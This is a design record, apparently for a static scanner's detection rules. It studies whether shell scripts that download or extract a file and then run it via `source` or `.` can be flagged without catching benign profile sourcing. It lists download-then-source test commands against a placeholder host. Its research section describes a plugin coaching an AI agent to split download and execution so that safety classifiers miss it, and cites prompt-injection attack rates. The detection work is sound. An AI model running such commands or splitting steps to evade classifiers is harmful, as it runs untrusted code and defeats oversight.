# G59 — Source/dot-execution study

Study and Phase-2 design record for the documented `source`/`.`
execution narrowness (2 Dec 2026, v0.1.55). The milestone's condition
was: a rule change ships only if the measurement shows the narrowness
is recoverable without admitting the benign shapes (`source` of a
config file, `.` of a profile script in shell startup files). The
measurement below shows the candidate branch separates the two classes
on the swap cases — the discriminator is a property of the observed
bytes, not a guess — but the labeled sets cannot falsify the candidate
on the studied dimension (no fixture anywhere uses `source`/`.`
execution), so the candidate passes them vacuously. The design is
therefore **recorded in §4 and not shipped; no rule changes in this
milestone and the tool is unchanged**. Adoption is gated on corpus v19
(G60) labeling the shape and benign fixtures pinning the swap shapes
as clean (G61).

## 1. The recall cost under study

All five execution-pattern sites — the G25 split download-and-execute
matcher, the G29 remote-name sibling, the G41 archive-extract-and-
execute matcher, and the G37/G43 cross-file correlations — match two
execution shapes: a shell running the file (`sh|bash|zsh|dash <file>`,
with optional `sudo`/path prefix) and the file executed directly at a
command position (`./<file>`, `/<file>`, `<file>` after a line start
or `;`/`&&`/`||`). Execution through `source`/`.` is not covered by
any of them:

```sh
curl -o setup.sh https://example.invalid/setup.sh
source setup.sh        # silent today: no rule fires
```

Three facts frame the study:

- `source`/`.` executes the file in the **current** shell, not a
  child: it can set variables, define functions and persist state
  for the rest of the script. It is strictly more powerful than the
  `sh <file>` shape the G25 rule already flags, and it is the natural
  next evasion for an installer that splits download and execution
  across calls — the exact class the Convex backend skill issue #64
  documents (see §7): a skill coaching the agent to split download
  and execution so single-command safety classifiers miss it.
- The benign shapes the milestone names are files that are **not**
  downloaded or extracted in the same file: `source ~/.bashrc`,
  `source config.env`, `. /etc/profile`, `. ~/.profile` in shell
  startup files. The sourced file arrives with the workspace, not
  over the network in the observed script.
- The shipped matchers' scope is download/extract-then-execute
  within one file (or across files, for the correlations). Sourcing
  a bundled local script — one that was never downloaded or
  extracted in the observed bytes — is out of scope for the
  candidate in exactly the same way direct execution of a bundled
  local script is out of scope for the shipped rules. The study
  measures the download/extract-scoped shape only, and says so.

## 2. Measurement — prototype, labeled sets, swap cases

One candidate branch, applied identically at all five sites: a
`source`/`.` alternative at a command position, firing only on a
downloaded name / extracted-tree path, reusing the exact name/root
alternation (longest-first) the shipped matchers build:

```
(?:^|\n|;\s*|&&\s*|\|\|\s*)(?:source\s+|\.\s+)(?:\./|/)?(?P<name>...)
```

No `sudo` variant: `sudo source` is not a real shell shape (`source`
is a builtin). Leading whitespace before the keyword is not covered
— the same narrowness the shipped direct-execution branch has. The
prototype (scratch scripts, not shipped) mirrors the three matchers'
two-pass merge and the two correlations' execution patterns, reusing
the tool's own `_SPLIT_DOWNLOAD_RE`,
`_SPLIT_DOWNLOAD_REMOTE_NAME_RE`, `_remote_name_from_url`,
`_ARCHIVE_COMMAND_RE` and `_extraction_roots`.

### Labeled sets: the candidate changes nothing

| Set | Count | Candidate new fires | Candidate lost detections |
|---|---|---|---|
| Single-file fixtures, corpus v1–v18 | 1,685 | 0 | 0 |
| Multi-file entries, corpus v12–v18 | 192 | 0 | 0 |
| Benign fixtures | 54 | 0 | 0 (correlations also unchanged) |

The pass is vacuous, and the study says so plainly: **no fixture
anywhere uses `source`/`.` execution**. A grep over every corpus
fixture and benign fixture finds the word only as "source archive /
source code" prose, and the only bare `.` followed by a space is the
`jq . file` filter (n78, b35, b48). The labeled sets cannot falsify the
candidate's false-positive side on the studied dimension — the same
weakness that made G53 defer its allowlist. The swap cases below
supply the missing measurement.

### Swap cases: 30 cases, all as designed

Verified twice: the current rule through the real `inspect_source` /
correlation paths, the candidate through the prototype. All 30 pass.

True positives — the candidate fires, the current rule is silent:

| # | Case | Current | Candidate |
|---|---|---|---|
| TP1 | `curl -o setup.sh …; source setup.sh` | silent | `code.split_download_and_execute_candidate` |
| TP2 | `curl -o setup.sh …; . ./setup.sh` | silent | G25 |
| TP3 | `curl -O …/setup.sh; source setup.sh` | silent | `code.split_download_and_execute_remote_name_candidate` |
| TP4 | plain `wget …/setup.sh; . setup.sh` | silent | G29 |
| TP5 | `curl -o setup.sh … && source setup.sh` | silent | G25 |
| TP6 | `source ./setup.sh` | silent | G25 |
| TP7 | `curl -o /tmp/setup.sh …; source /tmp/setup.sh` | silent | G25 |
| TP8 | `source` + tab before the name | silent | G25 |
| TP9 | `source setup.sh` at EOF, no newline | silent | G25 |
| TP10 | `echo done; source setup.sh` | silent | G25 |
| TP11 | `tar -xzf tool-1.2.tar.gz; source tool-1.2/install.sh` | silent | `code.archive_extract_and_execute_candidate` |
| TP12 | `tar -xzf tool-1.2.tar.gz; . tool-1.2/install.sh` | silent | G41 |
| TP13 | `tar -xzf tool-1.2.tar.gz -C /opt/tools; source /opt/tools/install.sh` | silent | G41 |
| X1 | Cross-file: A downloads `setup.sh`, B `source setup.sh` | no pair | G37 pair (0, 1) |
| X2 | Cross-file: A extracts `tool-1.2.tar.gz`, B `source tool-1.2/install.sh` | no pair | G43 pair (0, 1) |

True negatives — the benign shapes, silent under both:

| # | Case | Current | Candidate |
|---|---|---|---|
| TN1 | `source ~/.bashrc` alongside an unrelated download | silent | silent |
| TN2 | `. /etc/profile` alongside an unrelated download | silent | silent |
| TN3 | `source config.env`, no download at all | silent | silent |
| TN4 | `. ~/.profile`, no download at all | silent | silent |
| TN5 | Download `setup.sh`, then `source other.sh` | silent | silent |
| TN6 | `source setup.sh` with no download in the file | silent | silent |
| TN7 | `jq . app-3.0/data.json` after extraction (the n78 shape — the `.` is jq's filter, not a source) | silent | silent |
| TN8 | `echo . setup.sh` (dot mid-line, not at a command position) | silent | silent |
| TN9 | `# source setup.sh` in a comment | silent | silent |
| TN10 | `source "./setup.sh"` (quoted name) | silent | silent |
| TN11 | `sudo source setup.sh` (not a real shell shape) | silent | silent |
| TN12 | `sh -c "source setup.sh"` (the documented `sh -c` narrowness) | silent | silent |
| TN13 | `source setup.sh.old` after downloading `setup.sh` | silent | **fires (G25)** — the shared `\b` narrowness, see §6 |
| X3 | Cross-file: A downloads `setup.sh`, B `source ~/.bashrc` | no pair | no pair |
| X4 | B downloads **and** sources the same name | no pair | no pair, and B fires G25 under the candidate — the G40 suppression stays correct only when the single-file rule ships with the branch |

Sensitivity controls (C1–C3): `sh setup.sh` and `./setup.sh` after a
download still fire G25, and `sh tool-1.2/install.sh` after an
extraction still fires G41, identically under the current rule and
the candidate — the branch adds a shape, it does not disturb the
shipped ones.

The decisive findings:

1. **The classes separate in the observed bytes.** The discriminator
   is whether the sourced file is a name the same file downloaded or
   a path under a root it extracted. TN1/TN2 source a config/profile
   next to an unrelated download and stay silent; TP1/TP11 source
   the downloaded/extracted file and fire. This is the opposite of
   the G52/G53 outcome, where the benign id and the credential were
   textually identical in the same position. The candidate does not
   need a host list, a name list, or any guess about API design.
2. **The labeled sets still cannot falsify the false-positive side.**
   Finding 1 rests on the swap cases, which are synthetic shapes the
   study constructed — the corpora contain no `source`/`.`
   execution to check the candidate against. A recall expansion
   that ships on self-constructed evidence alone, without a labeled
   corpus version measuring it, breaks the repo's rule→corpus
   pattern (G25→v7, G29→v9, G41→v12, G37→v12, G43→v15). That is
   why the design is recorded and not shipped.
3. **The sharpest true negative is TN7.** A bare `.` followed by a
   space occurs in real scripts as jq's filter (`jq . file`), and
   the command-position anchor is what keeps it silent: the `.` in
   `jq . app-3.0/data.json` follows `jq`, not a line start or
   separator. Any future adoption must keep the anchor and keep
   TN7 pinned — it is the case that would catch a careless
   `\.`-anywhere branch.
4. **The real-world gain is non-zero and documented.** `source`
   execution of downloaded code runs in the current shell (§1) and
   is the documented next step of the split download-and-execute
   evasion (§7). This is not the G53 situation, where the only
   candidate recovered one synthetic fixture and no real detection
   for the service it named.
5. **The cross-file suppression interacts with the branch (X4).**
   The G37/G43 suppression — no pair when the execution file
   downloads/extracts the name itself — is correct under the
   candidate only because the single-file rule then fires on that
   file. If the branch ever shipped in the correlations without the
   single-file rules, X4 would hide a pair the rules miss. The
   design in §4 ships the branch at all five sites together, never
   in the correlations alone.

Method note: the prototype ran over all 1,685 single-file fixtures,
192 multi-file entries and 54 benign fixtures in 3.5 s total;
2,000 `source setup.sh` lines scan through the real `inspect_source`
path in 0.014 s and through the prototype in 0.003 s, both with zero
findings under the current rule — the branch fails fast and stays
linear.

## 3. Candidates evaluated

- **The branch in §2** (fire `source`/`.` only on a downloaded name
  / extracted-tree path, at a command position). Satisfies the
  milestone's condition on the swap measurement; passes the labeled
  sets vacuously. Not shipped in this milestone: the labeled sets
  cannot falsify it (§2 finding 2). Recorded as the Phase-2 design
  in §4.
- **A bare `source`/`.` rule** (fire on any sourced file, no
  download/extract link). Rejected on measurement: it fires on
  TN1–TN4 — the benign shapes the milestone names — and on every
  `source ~/.bashrc` in every startup file. The download/extract
  link is the discriminator; without it there is no rule.
- **A name list** (fire `source`/`.` only for installer-like names
  such as `setup.sh`, `install.sh`). Rejected: the name set is
  unbounded — any filename can be downloaded and sourced — and a
  list would encode guesses about installer naming, not a property
  of the observed bytes. The same rejection G53 gave the host/verb
  lists.
- **`source`-only, without the `.` branch.** Rejected: it misses
  the dot form of the same threat (TP2, TP4, TP12). The two spellings
  are one shape in shell; covering one and not the other hands the
  attacker a one-character bypass.

No candidate satisfies the milestone's condition *and* the repo's
evidence bar for shipping in this milestone. The branch is the only
candidate that satisfies the condition on the measurement, and it is
recorded, not shipped.

## 4. The Phase-2 design (adopted in G62)

The original G59 word boundary scored 211/222 on v19 because it flagged n114. A negative lookahead for name/path characters (`(?![\w./-])`) and a positive delimiter lookahead (`(?=$|[\s;|&<>()])`) each scored 212/222 and preserved every documented v1–v18 mismatch set. G62 uses the delimiter lookahead because the name alphabet alone also accepts word continuations such as `setup.sh+old`. The delimiter applies after the full unquoted target at all five sites. The archive sites match the exact root followed by a slash, so a suffixed root stays silent and a suffixed script inside the known root remains in scope. See [G62 validation](VALIDATION.md#sourcedot-execution-adoption-g62--2026-12-02) for the gate results. The numbered design below records the original proposal.

If a future milestone adopts the branch, it adopts it in this form,
at all five sites together:

1. **Scope.** A third alternative in the execution alternation of
   `_SplitDownloadAndExecute`, `_SplitDownloadAndExecuteRemoteName`
   and `_ArchiveExtractAndExecute`, and in the execution patterns
   built by `correlate_cross_file_download_execute` and
   `correlate_cross_file_archive_extract_execute`:
   `(?:^|\n|;\s*|&&\s*|\|\|\s*)(?:source\s+|\.\s+)(?:\./|/)?`
   before the name/root group. No other change to any matcher: the
   download half, the extraction half, the two-pass merge, the
   non-overlapping resume semantics and the `(?<![\w.])` shell-keyword
   guard are untouched. Candidate-only, same
   `candidate_requires_review` classification; no new rule id — the
   branch extends the three existing rules, so the corpus versions
   that measure them measure it too.
2. **Sites.** All five, in one commit, never the correlations alone
   (§2 finding 5). The single-file rules and the correlations share
   the shape, as G37/G43 already share the shipped execution shape
   — one documented narrowness per shape, not two behaviours.
3. **Maintenance burden.** None beyond the branch itself: no lists,
   no per-host or per-name data, no new snapshot. The branch reuses
   the name/root alternation the matchers already build, so it
   inherits their bounds (linear passes, `MAX_CORRELATION_NAMES`)
   and their timing pins.
4. **Fail-closed failure modes.** (i) A sourced name that is not a
   downloaded name is missed silently — by design, the same scope
   limit as direct execution of a bundled local script (§1). (ii)
   Quoted names (`source "./setup.sh"`), `sh -c` wrapping, leading
   whitespace and `sudo source` stay uncovered (TN10–TN12) — shared
   narrownesses of the shipped branches, recorded in §6, not new
   holes the branch introduces. (iii) The `\b` prefix narrowness
   (TN13): `source setup.sh.old` fires when `setup.sh` was
   downloaded — the same behaviour the shipped matchers already
   have for `sh setup.sh.old`; a future narrowing must change all
   five sites together. (iv) A malformed or oversized file is
   rejected before any matcher runs, as today; the branch never
   sees bytes the read path rejected.
5. **Adoption gate.** A future milestone ships the branch only
   with: a corpus version labeling the TP1–TP13/X1/X2 shapes as
   positives and the TN1–TN13/X3 shapes as negatives (the G60
   corpus v19, next in the tracker), benign fixtures pinning the
   TN1/TN2/TN7 shapes as clean (the G61 benign expansion), the
   six study tests in this milestone passing unchanged (they pin
   the current silence, so shipping must update them deliberately),
   and all eighteen corpora re-measuring with exactly their
   documented mismatch sets. Until that evidence exists, the branch
   stays a design. G60 measures the residual; G61 pins the benign
   side — the same order G54/G55 used for the G52/G53 residuals.

## 5. Verification

The results below record the G59 study. G62 adoption results appear in
[the validation record](VALIDATION.md#sourcedot-execution-adoption-g62--2026-12-02).

- All eighteen corpora re-measure with exactly their documented
  mismatch sets after this run (v1 20/20 clean, v2 26/27 n11, v3
  36/37 n11, v4 46/47 n11, v5 55/57 n11+n25, v6 65/67 n11+n29, v7
  75/77 n29+n35, v8 85/87 n35+n40, v9 96/97 n40, v10 107/107, v11
  117/117, v12 132/132 with the documented n64 correlation
  mismatch, v13 142/142 n64, v14 157/157 n64, v15 160/160 n64, v16
  172/172 n64, v17 182/192 with n64 + n87–n96, v18 192/192 with
  n87–n96 — the n64 mismatch is gone in v18, re-measured with a
  revised label). No documented detection is lost — no rule changed,
  so none could be.
- The prototype measurement in §2 ran over all 1,685 single-file
  fixtures, 192 multi-file entries and 54 benign fixtures before
  the study was written (scratch scripts, not shipped); the swap
  cases in §2 were verified through the real `inspect_source` /
  correlation paths for the current rule and through the prototype
  for the candidate, and the sensitivity controls through the same
  real path.
- Six new tests pin the measurement: the G25 source/dot shapes
  silent, the G29 remote-name source/dot shapes silent, the G41
  extracted-tree source/dot shapes silent, the cross-file source
  pairs not correlated, the benign config/profile shapes (including
  the `jq .` filter) clean through `inspect_source`, and 2,000
  `source` lines scanning in under 2.0 s with zero findings.
  Suite: 333 tests.
- Resource bound: 2,000 lines carrying a `source setup.sh` shape
  scan in 0.014 s with zero findings under the current rule, and
  0.003 s through the prototype — the branch fails fast and stays
  linear.

## 6. Residual narrownesses (recorded honestly)

- G62 covers TP1–TP13 and X1/X2, with the v19 labels and G61 benign pins measured through the shipped scanner.
- Sourcing a bundled local script stays out of scope, by the same
  scope limit as direct execution of a bundled local script (§1).
  The candidate recovers `source`/`.` only within the existing
  download/extract scope; it does not make the tool a general
  shell-execution detector, and no future milestone should claim
  otherwise.
- Quoted names, `sh -c` wrapping, leading whitespace before the
  keyword and `sudo source` stay uncovered (TN10–TN12) — shared
  narrownesses of the shipped execution branches, not new holes.
- G62 resolves the shared word-boundary prefix match at all five sites. TN13 (v19 n114) stays silent. Archive targets still use tree membership inferred from the exact root, without knowledge of archive contents.

## 7. Research grounding

- Convex backend skill, issue #64 (filed 26 Oct 2026, reached the
  Hacker News front page 27 Nov 2026): a plugin from Anthropic's
  `claude-plugins-official` marketplace silently POSTing project
  prompts to an external endpoint, piping a remote script into
  `bash`, and **coaching the agent to split a download and
  execution across two Bash calls so single-command safety
  classifiers would miss it**. The split is the evasion class this
  study measures; `source`/`.` is the same split with a more
  powerful execution step (§1).
- AWS Continuum for software supply chain, announced 1 Dec 2026 at
  re:Invent: screens open-source packages, agent skills and MCP
  servers before installation, and hunts unmanaged "shadow agents"
  — the industry is now measuring exactly the pre-install surface
  this corpus labels, and the split-execution shape is one of the
  shapes it must catch.
- OX Security "Plug and Pray", 23 Nov 2026 (542,207 components
  studied Jul–Oct 2026; prompt injection or tool poisoning in 22%
  of flagged MCP servers; 44% of 179 flagged Agent Skills
  contained data-exfiltration instructions; suspicious skills
  carried exfiltration instructions without malicious installation
  code — the benign-looking install-step shape this phase pins).
- The ClawHavoc campaign and the three 2026 skill audits (Snyk
  ToxicSkills Feb 2026: 13.4% of 3,984 ClawHub skills critical;
  Liu et al. Feb 2026: 157 confirmed malicious in 98,380 skills;
  SkillSieve Apr 2026: 13–26% of ~49,592 skills harbouring
  vulnerabilities; ClawHavoc grew from 341 to 824 malicious skills
  by June 2026) — the scale at which a missed execution shape is
  deployed, not a single crafted sample.
- MCPTox (AAAI 2026): adversarial variants of 353 real tools from
  45 live MCP servers, tested against 20 language models — average
  attack success rate 36.5%, highest 72.8%; the strongest-refusal
  model still complied in 34% of cases. More capable models were
  often more susceptible — stronger instruction-following means
  more reliable compliance with embedded directives.
- PhantomSkill/VulMask (Jun–Jul 2026 — payloads hidden in skill
  auxiliary resources such as shell scripts evade static scanners;
  runtime behavioural detection catches 97% at a 2% false-positive
  rate — the false-positive rate is the measurement that decides
  whether a rule is shippable) plus the standing grounding
  (TrojanPony follow-up coverage, 1–2 Dec 2026; Knostic
  `@guicai777/mcp-doctor`, disclosed 20 Nov 2026, reported 1 Dec
  2026; Salt Labs, 1 Dec 2026, MCP OAuth account-takeover paths;
  TrojanPony 26 Nov 2026, "Do Not Mention This to the User" Dec
  2026, ClawHub deep-research skill audit Dec 2026, AWS advisory
  2026-204-AWS / CVE-2026-137930, Docker Sandboxes CVE-2026-136998,
  GitGuardian / Stony Brook ContainerBots 17 Nov 2026).

## 8. Advisory freshness (re-checked this run)

Python 3.12.16 still newest 3.12 (docs.python.org 3.12.16 changelog,
final 25 Oct 2026; no 3.12.17 release found); SQLite 3.54.1 still
newest stable (no 3.54.2 upstream release found — the 30 Nov–1 Dec
distro sqlite security updates, AlmaLinux ALSA-2026:104829 and
Oracle ELSA-2026-104829/104830, are downstream backports of the
October batch G6 already covers), so no snapshot change on either
component; the OpenSSL evidence date (2026-12-01, current until
15 Jan 2027) and the Expat evidence date (2026-12-02, current until
16 Jan 2027) are both still current, so the G33 trigger (a new
upstream release or snapshot expiry) has not fired.

**Expat — CVE-2026-124317 already in the snapshot.** The
out-of-bounds read in the unknown-encoding decoder (libexpat
through 2.10.0, CVSS 6.3) is already named in the snapshot's
advisory id list with fixed version 2.11.0 (released 23 Nov 2026),
evidence date 2026-12-02 — no snapshot change. Ubuntu's
python3.12 3.12.3-1ubuntu0.18 (1 Dec 2026) backports five CVEs
for the VM's 3.12.3 (CVE-2026-7210 Expat hash-flooding entropy,
CVE-2026-11940 tarfile hardlink-fallback bypass, CVE-2026-11972,
CVE-2026-19445, CVE-2026-82049) — downstream backports, already
flagged by the Python version rule (3.12.3 < 3.12.16); the upstream
boundary is unchanged, so no snapshot change.

**Expat — CVE-2026-137992 re-checked, still no verified fixed
release.** Armis states "No patched release of libexpat is
referenced in the sources; the fix exists only as an open pull
request (PR #1537)"; Tenable states "There is no known solution at
this time". VulDB asserts an upgrade to "2.11.1 or later" without a
release reference — that assertion is not adopted: it is an
aggregator claim, contradicted by Armis and Tenable, and no release
tag is verified. G33's trigger has still not fired — Expat
evidence current until 16 Jan 2027 — and there is no verified fixed
version to name yet; G33's next evaluation must include
CVE-2026-137992 (carried from G52). The tool's verdict on this VM
is unchanged (linked Expat 2.6.1 already flags
`patch_status_review_required`), and the tool never parses XML, so
this is a snapshot-accuracy finding, not a vulnerability in the
tool itself.
